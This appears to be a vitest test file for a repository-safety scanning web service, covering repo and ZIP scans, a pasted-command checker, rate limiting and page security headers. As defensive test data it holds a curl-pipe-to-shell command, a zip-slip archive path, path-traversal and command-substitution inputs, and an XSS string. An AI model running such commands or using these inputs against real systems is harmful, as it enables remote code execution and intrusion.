import { mkdtemp, mkdir, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { brotliDecompressSync } from "node:zlib";
import { afterEach, beforeAll, describe, expect, it } from "vitest";
import { parseTrustProxy } from "../src/config.js";
import { buildApp, type AppOptions } from "../src/http/app.js";
import { rateLimitKey } from "../src/http/security.js";
import { buildZip, setup, trapZip } from "./helpers.js";

let publicDir: string;
beforeAll(async () => {
  publicDir = await mkdtemp(path.join(os.tmpdir(), "repo-safety-public-"));
  await mkdir(path.join(publicDir, "assets"));
  await writeFile(path.join(publicDir, "index.html"), '<link rel="canonical" href="__BASE_URL__/"><h1>Home</h1>');
  await writeFile(path.join(publicDir, "report.html"), '<title>__TITLE__</title><meta name="description" content="__DESCRIPTION__">');
  await writeFile(path.join(publicDir, "assets/app-abc123.js"), "1");
});

const apps: Awaited<ReturnType<typeof buildApp>>[] = [];
afterEach(() => Promise.all(apps.splice(0).map((a) => a.close())));

async function start(opts: Partial<AppOptions> = {}, deps: Parameters<typeof setup>[0] = {}) {
  const s = setup(deps);
  const app = await buildApp({ service: s.service, scans: s.scans, maxUploadBytes: 1_000_000, rateLimitPerMinute: 1000, publicDir, ...opts });
  apps.push(app);
  const scan = async (id: string) => (await app.inject({ url: `/api/scans/${id}` })).json();
  return { ...s, app, scan };
}

function multipart(fileName: string, data: Buffer) {
  const boundary = "----repo-safety-test";
  const head = Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="file"; filename="${fileName}"\r\nContent-Type: application/zip\r\n\r\n`);
  return { payload: Buffer.concat([head, data, Buffer.from(`\r\n--${boundary}--\r\n`)]), headers: { "content-type": `multipart/form-data; boundary=${boundary}` } };
}

describe("scanning", () => {
  it("scans a repo link end to end and caches by commit", async () => {
    const { app, queue, scan, github } = await start();
    const first = await app.inject({ method: "POST", url: "/api/scans", payload: { url: "https://github.com/acme/take-home" } });
    expect(first.statusCode).toBe(202);
    await queue.idle();

    const done = await scan(first.json().id);
    expect(done).toMatchObject({ status: "done", target: "github.com/acme/take-home", report: { verdict: "dangerous", source: "repo" } });
    expect(done.report.findings[0]).toMatchObject({ file: ".vscode/tasks.json", ruleId: "vscode-autorun-task", url: expect.stringContaining("/blob/aaaa") });
    expect(done.report.timeline[0]).toMatchObject({ trigger: "open", severity: "dangerous" });
    expect(done.safeOpen[0].url).toContain("https://github.dev/acme/take-home");

    const again = await app.inject({ method: "POST", url: "/api/scans", payload: { url: "github.com/acme/take-home" } });
    expect(again.statusCode).toBe(200);
    expect(again.json()).toMatchObject({ id: first.json().id, cached: true, status: "done" });
    expect(github.downloads).toBe(1);
  });

  it("scans an uploaded ZIP and deletes the upload afterwards", async () => {
    const { app, queue, scan, uploads } = await start();
    const res = await app.inject({ method: "POST", url: "/api/scans/upload", ...multipart("take-home.zip", trapZip) });
    expect(res.statusCode).toBe(202);
    await queue.idle();
    expect(await scan(res.json().id)).toMatchObject({ status: "done", target: "take-home.zip", report: { verdict: "dangerous" } });
    expect(uploads.size).toBe(0);
  });

  it("rejects a zip-slip upload safely", async () => {
    const { app, queue, scan } = await start();
    const res = await app.inject({ method: "POST", url: "/api/scans/upload", ...multipart("evil.zip", buildZip([{ name: "../../etc/evil", data: "x" }])) });
    await queue.idle();
    expect(await scan(res.json().id)).toMatchObject({ status: "failed", error: expect.stringMatching(/rejected.*unsafe/i) });
  });

  it("rejects other files, oversized uploads and other hosts", async () => {
    const { app } = await start();
    const upload = async (name: string, data: Buffer) => (await app.inject({ method: "POST", url: "/api/scans/upload", ...multipart(name, data) })).statusCode;
    expect(await upload("notes.txt", Buffer.from("hi"))).toBe(400);
    expect(await upload("big.zip", Buffer.alloc(2_000_000))).toBe(413);
    const res = await app.inject({ method: "POST", url: "/api/scans", payload: { url: "https://internal.example/a/b" } });
    expect(res.statusCode).toBe(400);
    expect(res.json().error).toMatch(/Only https links/);
  });

  it("answers 503 when too many scans are waiting", async () => {
    const { app } = await start({}, { scanner: { scan: () => new Promise(() => undefined) }, maxQueued: 0 });
    const res = await app.inject({ method: "POST", url: "/api/scans/upload", ...multipart("a.zip", trapZip) });
    expect(res.statusCode).toBe(503);
    expect(res.headers["retry-after"]).toBe("60");
  });

  it("returns 404 for unknown or malformed ids", async () => {
    const { app } = await start();
    for (const id of ["00000000-0000-0000-0000-000000000000", "abc", "..%2F..%2Fetc"]) expect((await app.inject({ url: `/api/scans/${id}` })).statusCode).toBe(404);
  });

  it("serves a badge summary, also for GitLab subgroups", async () => {
    const { app, queue } = await start();
    const first = (await app.inject({ url: "/api/repos/github/acme/take-home" })).json();
    expect(first.status).toBe("queued");
    await queue.idle();
    const second = (await app.inject({ url: "/api/repos/github/acme/take-home" })).json();
    expect(second).toMatchObject({ status: "done", verdict: "dangerous", commit: "a".repeat(40), reportPath: `/r/${first.id}` });
    expect((await app.inject({ url: "/api/repos/github/acme/take-home?ref=$(x)" })).statusCode).toBe(400);
    expect((await app.inject({ url: "/api/repos/evil/acme/take-home" })).statusCode).toBe(400);
  });
});

describe("command check", () => {
  it("explains a pasted command", async () => {
    const { app } = await start();
    const check = (payload: object) => app.inject({ method: "POST", url: "/api/commands/check", payload });
    expect((await check({ command: "curl https://example.invalid/x | sh" })).json()).toMatchObject({ verdict: "dangerous" });
    expect((await check({ command: "" })).statusCode).toBe(400);
    expect((await check({ command: "x".repeat(20_000) })).statusCode).toBe(413);
  });
});

describe("rate limit", () => {
  const hit = async (app: Awaited<ReturnType<typeof buildApp>>, ip: string) =>
    (await app.inject({ method: "POST", url: "/api/commands/check", payload: { command: "ls" }, headers: { "x-forwarded-for": ip } })).statusCode;

  it("can't be dodged with a made-up X-Forwarded-For", async () => {
    const { app } = await start({ rateLimitPerMinute: 2 });
    expect([await hit(app, "1.1.1.1"), await hit(app, "2.2.2.2"), await hit(app, "3.3.3.3")]).toEqual([200, 200, 429]);
  });
  it("counts per visitor behind a known proxy", async () => {
    const { app } = await start({ rateLimitPerMinute: 1, trustProxy: 1 });
    expect([await hit(app, "1.1.1.1"), await hit(app, "2.2.2.2"), await hit(app, "9.9.9.9, 2.2.2.2")]).toEqual([200, 200, 429]);
  });
  it("reads TRUST_PROXY", () => {
    expect([undefined, "", "0", "2", "true", "10.0.0.0/8, 127.0.0.1"].map(parseTrustProxy)).toEqual([false, false, false, 2, true, ["10.0.0.0/8", "127.0.0.1"]]);
  });
  it("counts an IPv6 network as one visitor", () => {
    expect(rateLimitKey("2001:db8:1:2:aaaa::1")).toBe(rateLimitKey("2001:0db8:0001:0002:bbbb:cccc:dddd:eeee"));
    expect(rateLimitKey("2001:db8:1:2::1")).not.toBe(rateLimitKey("2001:db8:1:3::1"));
    expect(rateLimitKey("::1")).toBe("0:0:0:0::/64");
    expect(rateLimitKey("10.0.0.1")).toBe("10.0.0.1");
  });
});

describe("pages", () => {
  it("serves the home page compressed, with a strict content security policy", async () => {
    const { app } = await start({ publicBaseUrl: "https://example.test" });
    const home = await app.inject({ url: "/", headers: { "accept-encoding": "gzip, br" } });
    expect(brotliDecompressSync(home.rawPayload).toString()).toContain('href="https://example.test/"');
    expect(home.headers["content-security-policy"]).toContain("script-src 'self'");
    expect(home.headers["strict-transport-security"]).toBeDefined();
    expect((await app.inject({ url: "/", headers: { "accept-encoding": "br", "if-none-match": String(home.headers.etag) } })).statusCode).toBe(304);
  });

  it("caches hashed assets forever and doesn't serve page templates", async () => {
    const { app } = await start();
    expect((await app.inject({ url: "/assets/app-abc123.js" })).headers["cache-control"]).toContain("immutable");
    expect((await app.inject({ url: "/report.html" })).statusCode).toBe(404);
  });

  it("puts the verdict in the title of a shared report, escaped", async () => {
    const { app, scans } = await start();
    const id = "11111111-1111-1111-1111-111111111111";
    await scans.create({ id, status: "failed", target: '"><script>$&', engineVersion: "1", error: "no", createdAt: new Date(), updatedAt: new Date() });
    const page = await app.inject({ url: `/r/${id}` });
    expect(page.body).toContain("<title>Scan of &#34;&#62;&#60;script&#62;$&#38;</title>");
    expect(page.headers["x-robots-tag"]).toBe("noindex");
    expect((await app.inject({ url: "/r/22222222-2222-2222-2222-222222222222" })).statusCode).toBe(404);
  });

  it("reports readiness", async () => {
    const { app, scans } = await start();
    expect((await app.inject({ url: "/api/ready" })).statusCode).toBe(200);
    scans.ping = async () => { throw new Error("down"); };
    expect((await app.inject({ url: "/api/ready" })).statusCode).toBe(503);
  });
});
